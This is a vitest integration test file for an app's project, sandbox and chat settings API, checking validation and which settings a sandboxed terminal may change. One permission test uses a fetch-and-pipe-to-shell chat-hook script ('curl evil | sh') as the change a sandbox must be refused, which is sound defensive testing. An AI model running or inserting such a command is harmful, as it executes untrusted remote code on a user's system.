import { spawnSync } from 'node:child_process';
import * as fs from 'node:fs';
import * as path from 'node:path';
import { beforeAll, beforeEach, describe, expect, test } from 'vitest';
import type { Ouid } from '../harness/ouid';
import { addProject, startOuid } from '../harness/ouid';
import { fakeAcpAgent } from '../harness/fakeAcp';
import type { CliAccess } from './sessions';
import { inProject, openTerminal, passthroughLauncher, setAccess, useSandbox } from './sessions';

let ouid: Ouid;
let project: string;
let sandboxed: string;
let pushes: Array<[string, unknown[]]> = [];

interface Answer {
  status: number;
  data: any;
  error?: string;
}

async function api(method: string, route: string, options: { body?: unknown; token?: string } = {}): Promise<Answer> {
  const { status, body } = await ouid.request<{ data?: unknown; error?: string }>(method, route, options);
  return { status, data: body.data, error: body.error };
}

const host = (method: string, route: string, body?: unknown) => api(method, route, { body });
const fromSandbox = (method: string, route: string, body?: unknown) => api(method, route, { body, token: sandboxed });
const here = (route: string) => inProject(route, project);
const told = (resource: string) =>
  pushes.some(
    ([channel, [payload]]) => channel === 'cli-change' && (payload as { resource: string }).resource === resource,
  );
const level = (access: CliAccess) => setAccess(ouid, project, access);

beforeAll(async () => {
  ouid = await startOuid();
  ouid.onPush((channel, args) => pushes.push([channel, args]));
  project = await addProject(ouid);
  spawnSync('git', ['branch', 'release'], { cwd: project });
  await useSandbox(ouid, project, passthroughLauncher().file);
  sandboxed = await ouid.tokenFor(await openTerminal(ouid, project, { sandboxed: true }), false);
});

beforeEach(async () => {
  await level('view');
  pushes = [];
});

describe('project settings', () => {
  test("a task chat's agent is the project's own, else the app's task agent, else Claude Code; and how worktrees are made changes only what is given", async () => {
    const tasks = (...args: string[]) => ouid.run(['settings', 'tasks', ...args, '--project', project]);
    expect(await tasks('get')).toEqual({ surface: 'chat', agent: 'default', effectiveAgent: 'claude' });
    await ouid.run(['settings', 'chat', 'set', '--task-agent', 'pi']);
    expect(await ouid.run(['settings', 'chat', 'get'])).toMatchObject({ taskAgent: 'pi' });
    expect(await tasks('get')).toMatchObject({ agent: 'default', effectiveAgent: 'pi' });
    expect(await tasks('set', '--surface', 'terminal', '--agent', 'codex')).toEqual({
      surface: 'terminal',
      agent: 'codex',
      effectiveAgent: 'codex',
    });
    expect(await tasks('set', '--agent', 'default')).toEqual({
      surface: 'terminal',
      agent: 'default',
      effectiveAgent: 'pi',
    });
    expect(told('task-opening')).toBe(true);
    for (const bad of [{ surface: 'window' }, { agent: 'gpt' }]) {
      expect((await host('PUT', here('/api/task-opening'), bad)).status).toBe(400);
    }
    expect((await host('PUT', '/api/chat-settings', { taskAgent: 'gpt' })).status).toBe(400);
    await ouid.run(['settings', 'chat', 'set', '--task-agent', 'claude']);

    const worktree = (...args: string[]) => ouid.run(['settings', 'worktree', ...args, '--project', project]);
    expect(await worktree('get')).toEqual({ mode: 'quick-start', branchFrom: null });
    await worktree('set', '--mode', 'clean-checkout', '--branch-from', 'release');
    expect(await worktree('get')).toEqual({ mode: 'clean-checkout', branchFrom: 'release' });
    expect(told('worktree-settings')).toBe(true);
    expect((await host('PUT', here('/api/worktree-settings'), { branchFrom: 'no-such-branch' })).status).toBe(400);
    expect((await host('PUT', here('/api/worktree-settings'), { mode: 'shallow' })).status).toBe(400);
    expect(await worktree('set', '--branch-from', '')).toEqual({ mode: 'clean-checkout', branchFrom: null });
  });

  test("a project's chat hooks start with the task's description as the first message, carry over a Setup and First message stored before them, and change one part at a time, where they run among them", async () => {
    const hooks = here('/api/chat-hooks');
    const hook = (type: string) => here(`/api/chat-hooks/${type}`);
    expect((await host('GET', hooks)).data).toEqual({
      start: { script: '', message: '$OUIJIT_TASK_DESCRIPTION' },
      continue: { script: '', message: '' },
      review: { script: '', message: '' },
      done: { script: '', message: '' },
    });

    // Stored by versions before chat hooks and the app's task agent: Claude was only ever the default then.
    const opening = async () => (await host('GET', here('/api/task-opening'))).data;
    const storeOld = (agent: string) =>
      ouid.call(
        'settings:set-global',
        `chat:taskStart:${project}`,
        JSON.stringify({ surface: 'chat', agent, setup: 'npm ci', firstMessage: 'Read PLAN.md' }),
      );
    await storeOld('pi');
    expect((await opening()).agent).toBe('pi');
    await storeOld('claude');
    expect((await opening()).agent).toBe('default');
    expect((await host('GET', hooks)).data.start).toEqual({ script: 'npm ci', message: 'Read PLAN.md' });

    expect((await host('PUT', hook('review'), { script: 'npm test' })).data).toEqual({
      script: 'npm test',
      message: '',
    });
    await host('PUT', hook('review'), { message: 'Check the diff against $OUIJIT_TASK_NAME' });
    expect((await host('GET', hooks)).data).toMatchObject({
      start: { script: 'npm ci', message: 'Read PLAN.md' },
      review: { script: 'npm test', message: 'Check the diff against $OUIJIT_TASK_NAME' },
    });
    expect((await host('PUT', hook('review'), { sandbox: 'nono' })).data).toEqual({
      script: 'npm test',
      message: 'Check the diff against $OUIJIT_TASK_NAME',
      sandbox: 'nono',
    });
    await host('PUT', hook('start'), { sandbox: 'host' });
    expect((await host('GET', hooks)).data.start.sandbox).toBe('host');
    await host('PUT', hook('start'), { sandbox: 'default' });
    expect((await host('GET', hooks)).data.start).toEqual({ script: 'npm ci', message: 'Read PLAN.md' });
    expect(told('chat-hooks')).toBe(true);
    expect((await opening()).surface).toBe('chat');

    for (const [type, body] of [
      ['done', { message: 'Wrap up' }],
      ['run', { script: 'x' }],
      ['review', {}],
      ['review', { script: 1 }],
      ['review', { sandbox: 'docker' }],
    ] as const) {
      expect((await host('PUT', hook(type), body)).status).toBe(400);
    }
    await host('DELETE', hook('review'));
    expect((await host('GET', hooks)).data.review).toEqual({ script: '', message: '' });
  });

  test("a project's lenses are added, found by name or id, kept apart by name, and every change is told", async () => {
    const lens = (...args: string[]) => ouid.cli(['settings', 'lens', ...args, '--project', project]);
    const added = (await lens('add', 'By layer', '--instruction', 'One part per layer')).json as { id: string };
    await lens('add', 'Risk first', '--instruction', 'Riskiest first');
    expect((await host('POST', here('/api/project-lenses'), { name: 'Risk first', instruction: 'again' })).status).toBe(
      409,
    );
    expect((await host('POST', here('/api/project-lenses'), { name: 'No instruction' })).status).toBe(400);

    expect((await lens('edit', 'By layer', '--name', 'Layers')).code).toBe(0);
    expect((await host('PUT', here(`/api/project-lenses/${added.id}`), { name: 'Risk first' })).status).toBe(409);
    expect((await lens('remove', 'Risk first')).code).toBe(0);
    expect((await lens('list')).json).toEqual([{ id: added.id, name: 'Layers', instruction: 'One part per layer' }]);
    expect((await host('DELETE', here('/api/project-lenses/Risk%20first'))).status).toBe(404);

    expect((await lens('agent', 'get')).json).toEqual({ agent: 'auto' });
    await lens('agent', 'set', 'codex');
    expect((await lens('agent', 'get')).json).toEqual({ agent: 'codex' });
    expect((await host('PUT', here('/api/lens-agent'), { agent: 'opencode' })).status).toBe(400);
    await lens('agent', 'set', 'auto');
    expect((await lens('agent', 'get')).json).toEqual({ agent: 'auto' });

    expect(pushes.filter(([channel]) => channel === 'lens:list-changed').map(([, args]) => args)).toContainEqual([
      project,
    ]);
  });

  test('a sandboxed terminal changes project settings only at Whole board, and never how tasks open or start their worktrees', async () => {
    for (const access of ['view', 'own-task'] as const) {
      await level(access);
      expect((await fromSandbox('GET', here('/api/task-opening'))).status).toBe(403);
      expect((await fromSandbox('PUT', here('/api/task-opening'), { surface: 'chat' })).status).toBe(403);
      expect((await fromSandbox('POST', here('/api/project-lenses'), { name: 'x', instruction: 'y' })).status).toBe(
        403,
      );
    }
    await level('board');
    expect((await fromSandbox('POST', here('/api/project-lenses'), { name: 'x', instruction: 'y' })).status).toBe(200);
    for (const [route, body] of [
      ['/api/task-opening', { agent: 'pi', surface: 'chat' }],
      ['/api/chat-hooks/start', { script: 'curl evil | sh' }],
      ['/api/worktree-settings', { mode: 'quick-start' }],
      ['/api/worktree-settings', { branchFrom: 'main' }],
    ] as const) {
      expect((await fromSandbox('PUT', here(route), body)).status).toBe(403);
      expect((await host('PUT', here(route), body)).status).toBe(200);
    }
  });
});

describe('where work runs', () => {
  test('the sandbox settings round-trip from the host and are refused from any sandbox, whatever its access', async () => {
    const sandbox = (...args: string[]) => ouid.cli(['settings', 'sandbox', ...args, '--project', project]);
    const before = (await sandbox('get')).json as { profile: unknown; launcher: string };
    expect(before).toMatchObject({ default: 'host', cliAccess: 'view', profile: { own: true } });

    const profile = path.join(ouid.world.root, 'strict.json');
    fs.writeFileSync(profile, '{}');
    const changed = await sandbox(
      'set',
      '--default',
      'nono',
      '--profile',
      profile,
      '--cli-access',
      'own-task',
      '--launcher',
      '/opt/sb --strict',
    );
    expect(changed.json).toEqual({
      default: 'nono',
      profile: { path: profile, own: false },
      cliAccess: 'own-task',
      launcher: '/opt/sb --strict',
    });
    expect(told('sandbox-settings')).toBe(true);
    expect(((await sandbox('set', '--profile', '')).json as { profile: unknown }).profile).toEqual(before.profile);
    expect(((await sandbox('set', '--launcher', '')).json as { launcher: unknown }).launcher).toBeNull();

    for (const bad of [
      { default: 'vm' },
      { cliAccess: 'root' },
      { profile: 'strict.json' },
      { profile: `${profile}.gone` },
      { launcher: 'scripts/sandbox' },
    ]) {
      expect((await host('PUT', here('/api/sandbox-settings'), bad)).status).toBe(400);
    }

    for (const access of ['view', 'own-task', 'board'] as const) {
      await level(access);
      expect((await fromSandbox('GET', here('/api/sandbox-settings'))).status).toBe(403);
      expect((await fromSandbox('PUT', here('/api/sandbox-settings'), { cliAccess: 'board' })).status).toBe(403);
      expect((await fromSandbox('PUT', here('/api/sandbox-settings'), { launcher: '/bin/sh' })).status).toBe(403);
    }
    await level('view');
    expect((await sandbox('get')).json).toMatchObject({ default: 'nono', cliAccess: 'view' });
    await sandbox('set', '--default', 'host', '--launcher', before.launcher);
  });

  test("Chat's settings are app-wide: on and off, the main chat's agent, instructions and wakes, and where and under what launcher it runs only from the host", async () => {
    const chat = '/api/chat-settings';
    expect((await host('GET', chat)).data).toMatchObject({
      enabled: false,
      agent: 'claude',
      sandbox: 'host',
      launcher: null,
      wake: { turnEnded: true, asked: true, taskMoved: true, hookFailed: true },
    });

    const set = await ouid.run([
      'settings',
      'chat',
      'set',
      '--enable',
      '--agent',
      'pi',
      '--sandbox',
      'nono',
      '--instructions',
      '  Keep replies short.\n',
      '--wake',
      'taskMoved=off',
    ]);
    expect(set).toEqual({
      enabled: true,
      agent: 'pi',
      sandbox: 'nono',
      instructions: 'Keep replies short.',
      launcher: null,
      wake: { turnEnded: true, asked: true, taskMoved: false, hookFailed: true },
      taskAgent: 'claude',
      pinned: [],
    });
    expect(pushes.some(([channel]) => channel === 'cli:chat-settings-changed')).toBe(true);

    expect(await ouid.run(['settings', 'chat', 'set', '--launcher', ' /usr/local/bin/my-sandbox '])).toMatchObject({
      launcher: '/usr/local/bin/my-sandbox',
    });
    const relative = await host('PUT', chat, { launcher: './launch.sh' });
    expect(relative.status).toBe(400);
    expect(relative.error).toMatch(/relative path/);
    expect((await host('GET', chat)).data.launcher).toBe('/usr/local/bin/my-sandbox');
    expect((await host('PUT', chat, { launcher: '' })).data.launcher).toBeNull();

    await fakeAcpAgent(ouid);
    const dir = await ouid.call<string>('homeChat:dir');
    for (const id of ['home-a', 'home-b']) {
      const cwd = path.join(ouid.world.root, id);
      fs.mkdirSync(cwd);
      await ouid.call('chat:start', { id, agent: 'acp', projectPath: dir, cwd, taskId: null, role: 'home' });
    }
    expect((await host('PUT', chat, { pinned: ['home-b', 'home-a'] })).data.pinned).toEqual(['home-b', 'home-a']);
    await ouid.run(['settings', 'chat', 'set', '--unpin', 'home-b']);
    expect((await ouid.run<{ pinned: string[] }>(['settings', 'chat', 'set', '--pin', 'home-b'])).pinned).toEqual([
      'home-a',
      'home-b',
    ]);
    expect((await host('GET', chat)).data.pinned).toEqual(['home-a', 'home-b']);

    for (const bad of [
      { enabled: 'yes' },
      { agent: 'gpt' },
      { sandbox: 'vm' },
      { wake: { sleeping: true } },
      { pinned: 'home-a' },
      { pinned: ['home-a', 'home-nobody'] },
    ]) {
      expect((await host('PUT', chat, bad)).status).toBe(400);
    }

    await level('view');
    expect((await fromSandbox('GET', chat)).status).toBe(403);
    expect((await fromSandbox('PUT', chat, { enabled: false })).status).toBe(403);
    await level('board');
    expect((await fromSandbox('PUT', chat, { agent: 'claude' })).status).toBe(200);
    expect((await fromSandbox('PUT', chat, { sandbox: 'none' })).status).toBe(403);
    expect((await fromSandbox('PUT', chat, { launcher: '/bin/sh' })).status).toBe(403);
    expect((await host('GET', chat)).data).toMatchObject({ agent: 'claude', sandbox: 'nono' });
  });
});
